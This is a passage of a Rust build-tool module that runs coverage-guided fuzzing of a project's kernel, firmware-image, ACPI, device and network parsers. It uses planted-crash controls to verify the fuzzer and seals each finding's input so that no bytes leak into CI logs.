//! `cargo xtask fuzz`: coverage-guided fuzzing on stable Rust (owner item 359; TASKS item 144;
//! CLAUDE.md §72).
//!
//! The targets are in `tests/fuzz`, a workspace of its own (`tests/fuzz/Cargo.toml`), built by
//! cargo-fuzz with `--sanitizer none`, which needs no nightly compiler
//! (`docs/toolchain/VERIFICATION.md`).
//!
//! **Where fuzzing runs** (the coordinating session's ruling of 2026-11-26):
//!
//! - The fuzzing runs themselves run in CI: each target for a fixed time, in a job of its own
//!   (`.github/workflows/ci.yml`, job `fuzz`). They are not part of `check`.
//! - On the development machine, only what developing the harnesses needs: short trial runs and
//!   replays, each in a turn on the machine. A run longer than [`LOCAL_LIMIT`] seconds is
//!   refused unless `CI` is set in the environment, as GitHub sets it.
//! - A crash, once minimized, becomes an ordinary host test in the crate it crashed, so `check`
//!   replays it in seconds on stable Rust, without libFuzzer.
//!
//! **What a run does:** it checks that the repository's workspace resolves no fuzzing crate
//! (`libfuzzer-sys` and `arbitrary` are host-only and stay in `tests/fuzz/Cargo.lock`; CLAUDE.md
//! §5), that the seeds are within their caps, and that cargo-fuzz is the recorded release; it
//! finds OpenSSL and holds the recipient certificate to its pinned fingerprint (`seal`); it
//! fetches the fuzz workspace's crates against its lock file, runs the harness's own tests
//! (what each writer writes reaches acceptance), builds the targets it will run, runs the control
//! [`CONTROL`], which must be found, then the target's own control if it has one
//! (`target_control`), and then the target for the time asked, from a scratch corpus seeded from
//! `tests/fuzz/seeds/<target>`. A crash or a timeout is minimized and sealed, and fails the run:
//! it is a finding, for the coordinating session.
//!
//! **A finding's input stays private** (TASKS item 290; the Chief Security Architect's FZ1 to FZ6
//! and FS1 to FS8 of 2026-12-07). Everything that runs a fuzz target, and OpenSSL, writes to a
//! hidden log ([`hidden_log`]) that is never printed, uploaded or cached: libFuzzer prints an
//! input as hex and Base64 and names its file by the input's SHA-1, and a harness's assertion or
//! panic can print its bytes, so filtering lines would not be enough. What xtask prints of a
//! finding is its target, its kind, its length, the sealed file's name and SHA-256, and counts
//! from libFuzzer's named statistics: never a byte of the input, its hash or libFuzzer's names
//! for it. The input itself leaves the runner only sealed to the owner's key (`seal`), in
//! `target/fuzz/<target>/sealed`, the one folder CI's job uploads. `cargo xtask fuzz audit`
//! searches the job's output for every form of every input kept, the controls' among them
//! (`audit`); that a finding exists stays public (FZ6).
//!
//! **The seeds** are written by the harness's own writers, its examples `seeds`, `seeds_acpi`,
//! `seeds_devices` and `seeds_network` (`tests/fuzz/harness/examples/`), each run by hand:
//! `cargo run --manifest-path tests/fuzz/Cargo.toml -p intuence-fuzz-harness --example <name>
//! -- tests/fuzz/seeds`. They are committed.
//!
//! **How CI installs cargo-fuzz** (TASKS item 315; the security register's SF-18 and SF-30).
//! `.github/ci/install-cargo-fuzz.sh` downloads the recorded release's crate from crates.io and
//! checks it against a pinned SHA-256 before it unpacks anything. It then builds the crate with
//! `--locked`, from the lock the crate carries, as `install-cargo-deny.sh` does: cargo-fuzz runs
//! before a finding is sealed and sees its input in the clear. The installer runs in CI alone. It
//! needs `sha256sum`, which macOS does not have, and fuzzing runs in CI (the ruling above). So on
//! the development Mac, `check_version`'s message still names `cargo install --locked`, which
//! takes the same release on crates.io's own checksum. This module's tests hold the installer
//! whole, against their own copy of its text (role 16's condition IF1), and to the release, the
//! digest and the order of its steps, and the provenance file to the digest.
//!
//! **What it cannot show:** fuzzing finds bugs and proves nothing (matrix row S73-12); a run
//! that finds nothing says only that the inputs it reached did not fail. Without a sanitizer,
//! memory errors inside `std` and `alloc` go unseen; every fuzzed crate forbids `unsafe`.

use std::fs;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::thread;
use std::time::{Duration, Instant};

use crate::process_tree::Running;
use crate::{Result, cargo, repo_root, run_step, target_dir};

mod audit;
mod seal;

/// The cargo-fuzz release recorded in `docs/toolchain/VERIFICATION.md` and the provenance file.
const CARGO_FUZZ: &str = "cargo-fuzz 0.13.2";
/// The fuzz workspace, from the repository's root.
const FUZZ_DIR: &str = "tests/fuzz";
/// The committed seeds, one directory per target.
const SEEDS_DIR: &str = "tests/fuzz/seeds";
/// The harness library, whose own tests run before any fuzzing.
const HARNESS_MANIFEST: &str = "tests/fuzz/harness/Cargo.toml";
/// A run's length when none is asked for.
const DEFAULT_SECONDS: u64 = 60;
/// The longest run allowed without `CI` set: minutes, on the development machine.
const LOCAL_LIMIT: u64 = 300;
/// The control: a planted crash behind a four-byte magic, which only coverage guidance finds in
/// a short run (`tests/fuzz/targets/smoke_finds.rs`).
const CONTROL: &str = "smoke_finds";
/// The bytes the control's crash starts with.
const CONTROL_MAGIC: &[u8; 4] = b"CTRL";
/// The longest the control may take; it is found in under a second on the development machine.
const CONTROL_SECONDS: u64 = 120;
/// libFuzzer's per-input time limit (the ruling on Q7): an input that runs longer is a finding.
const TIMEOUT_SECONDS: u64 = 10;
/// libFuzzer's memory limit, polled: a run that grows past it is a finding.
const RSS_LIMIT_MB: u64 = 2048;
/// The seeds' caps (the ruling on Q9): per target, and in all.
const SEEDS_PER_TARGET: u64 = 1 << 20;
const SEEDS_TOTAL: u64 = 4 << 20;
/// The crates that may appear only in the fuzz workspace's lock file (CLAUDE.md §5).
const HOST_ONLY: [&str; 2] = ["libfuzzer-sys", "arbitrary"];
/// The names of what libFuzzer writes for a failing input, which are also the kinds of finding.
const FINDINGS: [&str; 4] = ["crash-", "timeout-", "oom-", "leak-"];
/// The folder under a target's work folder that holds its sealed inputs: the only one CI's job
/// uploads (FS4).
const SEALED: &str = "sealed";
/// libFuzzer's final statistic that a run's count of executions is read from (FS3).
const EXECUTIONS: &str = "stat::number_of_executed_units:";

/// A fuzz target: its name, its largest input, its dictionary, if any, and its own control, if
/// it has one: a bin of the target's harness with a planted failure, which must be found from
/// the target's own seeds before the target runs (TASKS item 153). The plant's panic message
/// begins `planted (<control>)`, and the control's file calls the target's harness function
/// with `_planted` added to its name.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
struct Target {
    name: &'static str,
    max_len: usize,
    dict: Option<&'static str>,
    control: Option<&'static str>,
}

/// Every target but the smoke targets, in the order CI lists them.
const TARGETS: [Target; 24] = [
    target("vnbf_image", 128 * 1024),
    target("vnbf_image_built", 64 * 1024),
    target("loader_place", 128 * 1024),
    target("vcbor", 64 * 1024),
    target("vcbor_built", 16 * 1024),
    target("signature", 64 * 1024),
    target("signature_built", 64 * 1024),
    Target {
        name: "aml",
        max_len: 64 * 1024,
        dict: Some("dicts/aml.dict"),
        control: None,
    },
    target("aml_built", 16 * 1024),
    // ML-DSA-65's verifier under the committed real test keys (TASKS item 153); its largest
    // seed is 7,662 bytes.
    Target {
        name: "mldsa65",
        max_len: 8 * 1024,
        dict: None,
        control: Some("mldsa65_finds"),
    },
    // ACPI 6.6 §5.2's tables and the SPCR, fed to their parsers directly (TASKS item 153).
    Target {
        name: "acpi_tables",
        max_len: 64 * 1024,
        dict: Some("dicts/acpi.dict"),
        control: None,
    },
    target("acpi_tables_built", 16 * 1024),
    target("spcr", 4 * 1024),
    // The kernel's parsers of what a device hands it, through the kernel library's host build
    // (TASKS item 153, the device parsers).
    target("nvme", 8 * 1024),
    target("virtio", 4 * 1024),
    target("virtqueue", 8 * 1024),
    target("pci", 4 * 1024),
    // The kernel's network parsers the boot's proof runs (TASKS item 285): a mode byte and one
    // frame of at most 2036 bytes, what a receive buffer holds; a TFTP packet; and frames in the
    // proof's order, enough for a DHCP exchange and a TFTP transfer past a small limit.
    target("net_echo", 2 * 1024),
    target("net_udp", 2 * 1024),
    target("net_arp", 2 * 1024),
    target("dhcp_frame", 2 * 1024),
    target("dhcp_client", 16 * 1024),
    target("tftp_packet", 1024),
    target("tftp_download", 32 * 1024),
];

const fn target(name: &'static str, max_len: usize) -> Target {
    Target {
        name,
        max_len,
        dict: None,
        control: None,
    }
}

/// What a person asked for.
#[derive(Debug, PartialEq, Eq)]
enum Request {
    /// The targets, one per line.
    List,
    /// One target for a fixed time.
    Run { target: Target, seconds: u64 },
    /// One input, run once, to reproduce a finding: on the development machine only.
    Replay { target: Target, input: PathBuf },
    /// A job's output searched for every input kept (`audit`).
    Audit { output: PathBuf },
}

const USAGE: &str = "usage: cargo xtask fuzz list | <target> [--seconds N] | replay <target> \
                     <file> | audit <job output>";

/// Reads the command's arguments. `in_ci` lifts the local limit on a run's length, and refuses a
/// replay, which shows a target's own output.
fn parse(args: &[&str], in_ci: bool) -> Result<Request> {
    let find = |name: &str| {
        TARGETS
            .iter()
            .copied()
            .find(|t| t.name == name)
            .ok_or_else(|| format!("fuzz: no target `{name}` (`cargo xtask fuzz list`)"))
    };
    match args {
        ["list"] => Ok(Request::List),
        ["audit", output] => Ok(Request::Audit {
            output: PathBuf::from(output),
        }),
        ["replay", ..] if in_ci => Err(
            "fuzz: a replay shows the target's own output, which can print its input: it is \
             for the development machine, not CI (TASKS item 290)"
                .to_string(),
        ),
        ["replay", name, input] => Ok(Request::Replay {
            target: find(name)?,
            input: PathBuf::from(input),
        }),
        [name] => Ok(Request::Run {
            target: find(name)?,
            seconds: DEFAULT_SECONDS,
        }),
        [name, "--seconds", n] => {
            let seconds: u64 = n.parse().ok().filter(|&s| s > 0).ok_or_else(|| {
                format!("fuzz: --seconds wants a whole number above 0, not `{n}`")
            })?;
            if seconds > LOCAL_LIMIT && !in_ci {
                return Err(format!(
                    "fuzz: {seconds} s is a CI run; on the development machine a run lasts at \
                     most {LOCAL_LIMIT} s (the coordinating session's ruling: fuzzing runs in CI, \
                     and locally only short trials)"
                ));
            }
            Ok(Request::Run {
                target: find(name)?,
                seconds,
            })
        }
        _ => Err(USAGE.to_string()),
    }
}

/// Where a run's findings go: OpenSSL, the recipient certificate if one is committed, and the
/// hidden log.
struct Sealing {
    openssl: seal::OpenSsl,
    recipient: Option<seal::Recipient>,
    hidden: PathBuf,
}

/// The sealing of a run of `target`. The recipient is held to `pin` first, so that a file that
/// is not exactly one certificate, or a certificate that is not the pinned one, stops the run
/// before OpenSSL is looked for or started and before anything is fetched or built (FS4, R1 (a),
/// R13). Then OpenSSL is found by `find`, and the hidden log is emptied.
fn sealing_for(
    root: &Path,
    pin: Option<&str>,
    target: &str,
    find: impl FnOnce() -> Result<seal::OpenSsl>,
) -> Result<Sealing> {
    let recipient = seal::recipient_with(root, pin, &target_dir().join(seal::CHECKED_COPY))?;
    Ok(Sealing {
        openssl: find()?,
        recipient,
        hidden: hidden_log(target)?,
    })
}

/// What the error of a run that found something says after the finding itself, in CI and on a
/// machine alike (R5).
const FINDING_NOTE: &str = "Only the files named above as sealed are uploaded; the input itself \
                            stays on the machine that ran it, and a CI runner is discarded with \
                            its job. A parser's finding is a security finding.";

/// `cargo xtask fuzz …`, in a turn on the machine (the caller takes it).
pub(crate) fn run(args: &[&str]) -> Result {
    let request = parse(args, std::env::var_os("CI").is_some())?;
    match &request {
        Request::List => {
            for t in TARGETS {
                println!("{}", t.name);
            }
            return Ok(());
        }
        Request::Audit { output } => {
            return audit::audit(
                output,
                &target_dir().join("fuzz"),
                &repo_root().join(FUZZ_DIR).join("artifacts"),
            );
        }
        _ => {}
    }
    let root = repo_root();
    let sealing = match &request {
        Request::Run { target, .. } => Some(sealing_for(
            &root,
            seal::RECIPIENT_FINGERPRINT,
            target.name,
            seal::find_openssl,
        )?),
        _ => None,
    };
    check_isolation(
        &fs::read_to_string(root.join("Cargo.lock"))
            .map_err(|e| format!("fuzz: Cargo.lock: {e}"))?,
    )?;
    check_seeds(&seed_sizes(&root)?)?;
    check_version()?;
    let fuzz_manifest = root.join(FUZZ_DIR).join("Cargo.toml");
    run_step(
        cargo()
            .args(["fetch", "--locked", "--manifest-path"])
            .arg(&fuzz_manifest),
    )?;
    // The harness's tests, their own output kept by the test runner: a test that expects a panic
    // prints none of it, and the audit fails on any panic that does reach the job's output (R4).
    run_step(offline(cargo()).args(["test", "--locked", "--manifest-path", HARNESS_MANIFEST]))?;
    match (request, sealing) {
        (Request::Run { target, seconds }, Some(sealing)) => {
            match &sealing.recipient {
                Some(_) => println!(
                    "xtask: fuzz: a finding's input is sealed to {} with {}",
                    seal::RECIPIENT,
                    sealing.openssl.version
                ),
                None => println!(
                    "xtask: fuzz: no recipient certificate is committed yet (owner item 512): a \
                     finding is reported by its kind and length, and its input is uploaded \
                     nowhere"
                ),
            }
            println!(
                "xtask: fuzz: libFuzzer's, tmin's, the targets' and OpenSSL's own output goes to \
                 {}, which is never printed or uploaded",
                sealing.hidden.display()
            );
            let mut built = vec![CONTROL, target.name];
            built.extend(target.control);
            for name in built {
                build(&root, name)?;
            }
            control(&root, &sealing)?;
            if let Some(own) = target.control {
                target_control(&root, target, own, &sealing)?;
            }
            fuzz(&root, target, seconds, &sealing)
        }
        (Request::Replay { target, input }, _) => {
            // The input is named by the person who asked, and not again: no message of this
            // tool names a finding's file (RR1).
            let status = libfuzzer(&root, target.name)
                .arg(&input)
                .status()
                .map_err(|e| format!("fuzz: cannot start cargo fuzz: {e}"))?;
            if status.success() {
                println!(
                    "xtask: fuzz: {} ran the input given without failing",
                    target.name
                );
                Ok(())
            } else {
                Err(format!("fuzz: {} fails on the input given", target.name))
            }
        }
        (Request::Run { .. }, None) => {
            Err("fuzz: a run's recipient was not checked before it started".to_string())
        }
        (Request::List | Request::Audit { .. }, _) => Ok(()),
    }
}

/// `cargo xtask check`'s step (the coordinating session's ruling on Q16): the fuzz workspace
/// type-checked as cargo-fuzz builds it, with `--cfg fuzzing`, every target of both its crates,
/// without the coverage pass and without running anything. A harness that drifts from a
/// parser's interface then fails `check`, and not only CI's fuzz jobs. Its own target directory
/// keeps it from rebuilding anything of the workspace's.
pub(crate) fn type_check() -> Result {
    run_step(
        cargo()
            .args([
                "check",
                "--locked",
                "--workspace",
                "--all-targets",
                "--manifest-path",
            ])
            .arg(repo_root().join(FUZZ_DIR).join("Cargo.toml"))
            .env("RUSTFLAGS", "--cfg fuzzing")
            .env_remove("CARGO_ENCODED_RUSTFLAGS")
            .env("CARGO_TARGET_DIR", target_dir().join("fuzz-check")),
    )
}

/// Cargo with the network off: after `fetch --locked`, every crate comes from the lock file.
fn offline(mut c: Command) -> Command {
    c.env("CARGO_NET_OFFLINE", "true");
    c
}

/// The hidden log of a run of `target` (FZ1): under the runner's own temporary folder in CI,
/// which no step uploads, or under the target directory; emptied at the start of each run.
fn hidden_log(target: &str) -> Result<PathBuf> {
    let dir = std::env::var_os("RUNNER_TEMP")
        .map(PathBuf::from)
        .unwrap_or_else(target_dir)
        .join("fuzz-hidden");
    fs::create_dir_all(&dir).map_err(|e| format!("fuzz: {}: {e}", dir.display()))?;
    let log = dir.join(format!("{target}.log"));
    fs::write(&log, b"").map_err(|e| format!("fuzz: {}: {e}", log.display()))?;
    Ok(log)
}

/// Sends `command`'s standard output and error to the end of the hidden log `log`, and gives it
/// no input (FZ1, FS3): what it prints is never shown.
fn hidden<'a>(command: &'a mut Command, log: &Path) -> Result<&'a mut Command> {
    let file = fs::OpenOptions::new()
        .create(true)
        .append(true)
        .open(log)
        .map_err(|e| format!("fuzz: {}: {e}", log.display()))?;
    let again = file
        .try_clone()
        .map_err(|e| format!("fuzz: {}: {e}", log.display()))?;
    Ok(command
        .stdin(Stdio::null())
        .stdout(Stdio::from(file))
        .stderr(Stdio::from(again)))
}

/// `cargo fuzz build` for `name`, with its output shown: it compiles and runs nothing, so it
/// carries no input, and a target that does not build says why in the job's log. The runs that
/// follow find it built.
fn build(root: &Path, name: &str) -> Result {
    run_step(
        offline(cargo())
            .args(["fuzz", "build", "--fuzz-dir"])
            .arg(root.join(FUZZ_DIR))
            .args(["--sanitizer", "none", name]),
    )
}

/// `cargo fuzz run` for `target` in the fuzz workspace, without a sanitizer, offline; what
/// follows is the corpus or the input, then libFuzzer's options after a `--`. It starts the fuzz
/// target, a test program of first-party libraries: one of the two places
/// `host_tools::FUZZ_RUNS` lists, by decision item 365, which also asks that `fuzz` and `run`
/// stand together in one list.
fn libfuzzer(root: &Path, target: &str) -> Command {
    let mut c = offline(cargo());
    c.args(["fuzz", "run", "--fuzz-dir"])
        .arg(root.join(FUZZ_DIR))
        .args(["--sanitizer", "none", target]);
    c
}

/// libFuzzer's options for a fixed-time run of `target`.
fn options(target: Target, root: &Path, seconds: u64, artifacts: &Path) -> Vec<String> {
    let mut o = vec![
        format!("-max_total_time={seconds}"),
        format!("-timeout={TIMEOUT_SECONDS}"),
        format!("-rss_limit_mb={RSS_LIMIT_MB}"),
        format!("-max_len={}", target.max_len),
        format!("-artifact_prefix={}/", artifacts.display()),
        "-print_final_stats=1".to_string(),
    ];
    if let Some(dict) = target.dict {
        o.push(format!(
            "-dict={}",
            root.join(FUZZ_DIR).join(dict).display()
        ));
    }
    o
}

/// A fresh scratch directory under the target directory.
fn fresh(dir: &Path) -> Result {
    if dir.exists() {
        fs::remove_dir_all(dir).map_err(|e| format!("fuzz: {}: {e}", dir.display()))?;
    }
    fs::create_dir_all(dir).map_err(|e| format!("fuzz: {}: {e}", dir.display()))
}

/// The files of `dir` whose names begin as libFuzzer names a failing input.
fn findings(dir: &Path) -> Vec<PathBuf> {
    let mut found: Vec<PathBuf> = fs::read_dir(dir)
        .into_iter()
        .flatten()
        .flatten()
        .map(|e| e.path())
        .filter(|p| kind(p).is_some())
        .collect();
    found.sort();
    found
}

/// The kind of finding libFuzzer's name for a file says (`crash`, `timeout`, `oom`, `leak`).
fn kind(path: &Path) -> Option<&'static str> {
    let name = path.file_name()?.to_str()?;
    FINDINGS
        .iter()
        .copied()
        .find(|f| name.starts_with(f))
        .map(|f| f.trim_end_matches('-'))
}

/// The control: [`CONTROL`] must find its planted crash within [`CONTROL_SECONDS`], or this
/// build's coverage instrumentation is not working and no run of it can be trusted.
fn control(root: &Path, sealing: &Sealing) -> Result {
    let work = target_dir().join("fuzz").join(CONTROL);
    let corpus = work.join("corpus");
    let artifacts = work.join("artifacts");
    fresh(&corpus)?;
    fresh(&artifacts)?;
    println!("xtask: fuzz: the control {CONTROL} must find its planted crash");
    let mut run = libfuzzer(root, CONTROL);
    run.arg(&corpus)
        .arg("--")
        .arg(format!("-max_total_time={CONTROL_SECONDS}"))
        .arg("-seed=1")
        .arg(format!("-artifact_prefix={}/", artifacts.display()));
    let status = hidden(&mut run, &sealing.hidden)?
        .status()
        .map_err(|e| format!("fuzz: cannot start cargo fuzz: {e}"))?;
    let found = findings(&artifacts)
        .iter()
        .any(|p| fs::read(p).is_ok_and(|b| b.starts_with(CONTROL_MAGIC)));
    if !status.success() && found {
        println!("xtask: fuzz: the control's crash was found and kept: the instrumentation works");
        Ok(())
    } else {
        Err(format!(
            "fuzz: the control {CONTROL} did not find its planted crash in {CONTROL_SECONDS} s \
             (exit {status}): this build's coverage guidance is not working, so no run of it can \
             be trusted"
        ))
    }
}

/// Copies `target`'s committed seeds into `corpus`, and returns how many there were.
fn seed_corpus(root: &Path, target: Target, corpus: &Path) -> Result<usize> {
    let seeds = root.join(SEEDS_DIR).join(target.name);
    let mut seeded = 0;
    for entry in fs::read_dir(&seeds).into_iter().flatten().flatten() {
        let from = entry.path();
        if from.is_file() {
            fs::copy(&from, corpus.join(entry.file_name()))
                .map_err(|e| format!("fuzz: a seed of {}: {e}", seeds.display()))?;
            seeded += 1;
        }
    }
    Ok(seeded)
}

/// A target's own control (TASKS item 153): `control`, the target's harness with a planted
/// failure, must crash within [`CONTROL_SECONDS`] from the target's seeds, or the target does not
/// reach the path the plant guards. Its crash must fail the control again with the plant's own
/// message, `planted (<control>)`, and the target itself must pass it: so the failure was the
/// plant's. A crash the target fails too is a finding of its own, kept with the target's
/// findings, minimized and sealed.
fn target_control(root: &Path, target: Target, control: &str, sealing: &Sealing) -> Result {
    let work = target_dir().join("fuzz").join(control);
    let corpus = work.join("corpus");
    let artifacts = work.join("artifacts");
    fresh(&corpus)?;
    fresh(&artifacts)?;
    seed_corpus(root, target, &corpus)?;
    println!("xtask: fuzz: the control {control} must find its planted failure");
    let mut run = libfuzzer(root, control);
    run.arg(&corpus)
        .arg("--")
        .arg(format!("-max_total_time={CONTROL_SECONDS}"))
        .arg(format!("-max_len={}", target.max_len))
        .arg(format!("-timeout={TIMEOUT_SECONDS}"))
        .arg(format!("-rss_limit_mb={RSS_LIMIT_MB}"))
        .arg("-seed=1")
        .arg(format!("-artifact_prefix={}/", artifacts.display()));
    let status = hidden(&mut run, &sealing.hidden)?
        .status()
        .map_err(|e| format!("fuzz: cannot start cargo fuzz: {e}"))?;
    let found = findings(&artifacts);
    let crash = match control_crash(!status.success(), &found) {
        Ok(crash) => crash.to_path_buf(),
        Err(ControlMiss::NotACrash) => {
            // A timeout, a lack of memory or a leak in the harness the control shares with the
            // target: a finding of its own, sealed and reported as one (R5).
            let kept = kept_as_target_s(target, &found)?;
            return Err(format!(
                "fuzz: FINDING in {}'s harness: its control {control} stopped (exit {status}) on \
                 a {}, not on a crash, so not on its plant. {FINDING_NOTE}\n{}",
                target.name,
                found.first().and_then(|p| kind(p)).unwrap_or("finding"),
                report(root, target, &kept, sealing)
            ));
        }
        Err(ControlMiss::NotReached) => {
            return Err(format!(
                "fuzz: the control {control} kept no crash in {CONTROL_SECONDS} s (exit \
                 {status}): {} does not reach the path its plant guards, or the control did not \
                 run",
                target.name
            ));
        }
    };
    control_replays(root, target, control, &crash, sealing, &bounded)
}

/// The two replays of a control's crash: on the control, which must fail again with its plant's
/// message, and on the target, which must pass. Each is run by `run` within its bound, which in
/// a run is [`bounded`] (RR3).
fn control_replays(
    root: &Path,
    target: Target,
    control: &str,
    crash: &Path,
    sealing: &Sealing,
    run: &dyn Fn(&mut Command, &str, Duration) -> Ended,
) -> Result {
    // Both replays carry the run's own limits and are bounded by the clock, so the control stage
    // ends inside the job's time; a replay stopped at its bound is a finding of its own, sealed and
    // reported as a control's timeout is (RR3, R5).
    let hung = |on: &str| -> Result {
        let kept = kept_as_target_s(target, &[crash.to_path_buf()])?;
        Err(format!(
            "fuzz: FINDING in {}'s harness: the replay of its control {control}'s crash on {on} \
             ran past its bound of {REPLAY_SECONDS} s, so it hangs, and not on its plant. \
             {FINDING_NOTE}\n{}",
            target.name,
            report_by(root, target, &kept, sealing, run)
        ))
    };
    // The plant's message is read from the control's own words, kept in a log of their own beside
    // the hidden log and never shown.
    let words = sealing.hidden.with_extension("replay.log");
    fs::write(&words, b"").map_err(|e| format!("fuzz: {}: {e}", words.display()))?;
    let mut again = replay_command(root, control, crash);
    let shown = match run(
        hidden(&mut again, &words)?,
        &format!("cargo fuzz run {control} on its crash"),
        Duration::from_secs(REPLAY_SECONDS),
    ) {
        Ended::Stopped => return hung(control),
        ended => plant_shown(
            ended == Ended::Failed,
            &fs::read_to_string(&words).unwrap_or_default(),
            control,
        ),
    };
    let mut replay = replay_command(root, target.name, crash);
    let replay = run(
        hidden(&mut replay, &sealing.hidden)?,
        &format!("cargo fuzz run {} on its control's crash", target.name),
        Duration::from_secs(REPLAY_SECONDS),
    );
    if replay == Ended::Stopped {
        return hung(target.name);
    }
    match control_outcome(shown, replay == Ended::Passed) {
        ControlOutcome::ThePlants => {
            println!(
                "xtask: fuzz: the control's crash was found, it fails the control again with its \
                 plant's message, and {} passes it: it was the plant's",
                target.name
            );
            Ok(())
        }
        ControlOutcome::Unexplained => Err(format!(
            "fuzz: the control {control}'s crash does not fail it again with its plant's \
             message, and {} passes it: the control is not the target with its plant",
            target.name
        )),
        ControlOutcome::Finding => {
            let kept = kept_as_target_s(target, &[crash.to_path_buf()])?;
            Err(format!(
                "fuzz: FINDING in {}: the crash its control {control} found fails the target too, \
                 or the target did not build. {FINDING_NOTE}\n{}",
                target.name,
                report_by(root, target, &kept, sealing, run)
            ))
        }
    }
}

/// How long one replay of a control's crash may run, by the clock (RR3).
const REPLAY_SECONDS: u64 = 120;

/// A replay of `input` on the fuzz target `name`, once, with the run's own `-timeout` and
/// `-rss_limit_mb` (RR3).
fn replay_command(root: &Path, name: &str, input: &Path) -> Command {
    let mut c = libfuzzer(root, name);
    c.arg(input)
        .arg("--")
        .arg(format!("-timeout={TIMEOUT_SECONDS}"))
        .arg(format!("-rss_limit_mb={RSS_LIMIT_MB}"));
    c
}

/// Copies `found`, a target's control's findings, to where the target's own are kept and the
/// audit searches, both that folder and the target's sealed folder emptied first (R9); the
/// copies, to be reported and sealed with the target's. A copy that fails names the folder, never
/// the file: libFuzzer names a finding's file by its input's SHA-1, which gives a short input
/// back (RR1, FS3, FS5).
fn kept_as_target_s(target: Target, found: &[PathBuf]) -> Result<Vec<PathBuf>> {
    let work = target_dir().join("fuzz").join(target.name);
    let kept_dir = work.join("artifacts");
    fresh(&kept_dir)?;
    fresh(&work.join(SEALED))?;
    found
        .iter()
        .map(|from| {
            let to = kept_dir.join(from.file_name().unwrap_or_default());
            fs::copy(from, &to)
                .map(|_| to.clone())
                .map_err(|e| format!("fuzz: a copy of a finding into {}: {e}", kept_dir.display()))
        })
        .collect()
}

/// Why a target's control run showed no crash of its plant.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum ControlMiss {
    /// It kept no crash: it did not reach its plant, or did not run.
    NotReached,
    /// It stopped on a timeout, a lack of memory or a leak: not a crash, so not the plant.
    NotACrash,
}

/// The crash a target's control run kept, if the run failed on one.
fn control_crash(run_failed: bool, found: &[PathBuf]) -> std::result::Result<&Path, ControlMiss> {
    let crash = found.iter().find(|p| kind(p) == Some("crash"));
    match crash {
        Some(crash) if run_failed => Ok(crash),
        _ if run_failed && !found.is_empty() => Err(ControlMiss::NotACrash),
        _ => Err(ControlMiss::NotReached),
    }
}

/// Whether the control's replay of its crash failed with its plant's own message.
fn plant_shown(failed: bool, stderr: &str, control: &str) -> bool {
    failed && stderr.contains(&format!("planted ({control})"))
}

/// What a target's control showed, once its crash has been replayed on the control and on the
/// target.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum ControlOutcome {
    /// The crash was the plant's, and the target passes it.
    ThePlants,
    /// The target fails the crash too: a finding.
    Finding,
    /// The crash is not the plant's, yet the target passes it.
    Unexplained,
}

const fn control_outcome(plant_shown: bool, target_passed: bool) -> ControlOutcome {
    match (plant_shown, target_passed) {
        (true, true) => ControlOutcome::ThePlants,
        (_, false) => ControlOutcome::Finding,
        (false, true) => ControlOutcome::Unexplained,
    }
}

/// One fixed-time run of `target`, from a scratch corpus seeded from its committed seeds.
fn fuzz(root: &Path, target: Target, seconds: u64, sealing: &Sealing) -> Result {
    let work = target_dir().join("fuzz").join(target.name);
    let corpus = work.join("corpus");
    let artifacts = work.join("artifacts");
    fresh(&corpus)?;
    fresh(&artifacts)?;
    fresh(&work.join(SEALED))?;
    let seeds = root.join(SEEDS_DIR).join(target.name);
    let seeded = seed_corpus(root, target, &corpus)?;
    println!(
        "xtask: fuzz: {} for {seconds} s from {seeded} seeds ({})",
        target.name,
        seeds.display()
    );
    let mut run = libfuzzer(root, target.name);
    run.arg(&corpus)
        .arg("--")
        .args(options(target, root, seconds, &artifacts));
    let status = hidden(&mut run, &sealing.hidden)?
        .status()
        .map_err(|e| format!("fuzz: cannot start cargo fuzz: {e}"))?;
    let executions = executions(&fs::read_to_string(&sealing.hidden).unwrap_or_default());
    let ran = executions.map_or_else(String::new, |n| format!(", {n} executions"));
    let found = findings(&artifacts);
    if status.success() && found.is_empty() {
        println!(
            "xtask: fuzz: {} ran {seconds} s and found nothing{ran}",
            target.name
        );
        return Ok(());
    }
    Err(format!(
        "fuzz: FINDING in {} (exit {status}{ran}). {FINDING_NOTE}\n{}",
        target.name,
        report(root, target, &found, sealing)
    ))
}

/// The count of executions the last of libFuzzer's final statistics in `hidden` gives, read
/// from that named field alone, digits only (FS3).
fn executions(hidden: &str) -> Option<u64> {
    hidden
        .lines()
        .filter_map(|l| l.trim().strip_prefix(EXECUTIONS))
        .filter_map(|n| {
            let n = n.trim();
            (!n.is_empty() && n.bytes().all(|b| b.is_ascii_digit()))
                .then(|| n.parse().ok())
                .flatten()
        })
        .next_back()
}

/// Reports `inputs`, a run's findings, and leaves only sealed files to upload (FZ1, FS3, FS4).
/// Each input is first sealed as it was found, so that its sealed file exists before `tmin`
/// starts on any of them; then each is minimized with the run's own limits and a bound on the
/// clock, and its smallest form is sealed too if it is smaller (R2). Each line is printed as it
/// is made, so a job that ends during `tmin` still shows what it had sealed, and the step that
/// uploads them runs on a cancelled job too. The line returned closes the report.
fn report(root: &Path, target: Target, inputs: &[PathBuf], sealing: &Sealing) -> String {
    report_by(root, target, inputs, sealing, &bounded)
}

/// [`report`], with `tmin` run by `run`, which in a run is [`bounded`].
fn report_by(
    root: &Path,
    target: Target,
    inputs: &[PathBuf],
    sealing: &Sealing,
    run: &dyn Fn(&mut Command, &str, Duration) -> Ended,
) -> String {
    let sealed_dir = target_dir().join("fuzz").join(target.name).join(SEALED);
    report_with(target.name, inputs, &sealed_dir, sealing, &|input| {
        minimize(root, target, input, &sealing.hidden, run)
    });
    format!(
        "  {} input(s) in all, each in the lines above; only what they name as sealed leaves \
         the machine, from {}",
        inputs.len(),
        sealed_dir.display()
    )
}

/// [`report`]'s lines, sealed into `sealed_dir`, with `minimize` giving an input's smallest
/// form.
fn report_with(
    target: &str,
    inputs: &[PathBuf],
    sealed_dir: &Path,
    sealing: &Sealing,
    minimize: &dyn Fn(&Path) -> PathBuf,
) -> Vec<String> {
    let shown = |line: String| {
        println!("{line}");
        line
    };
    let mut lines: Vec<String> = inputs
        .iter()
        .enumerate()
        .map(|(n, input)| {
            let what = kind(input).unwrap_or("finding");
            shown(sealed_line(
                &format!("{}: a {what}", n + 1),
                input,
                sealed_dir,
                &format!("{target}-{}.p7m", n + 1),
                sealing,
            ))
        })
        .collect();
    let length = |p: &Path| fs::metadata(p).map(|m| m.len()).ok();
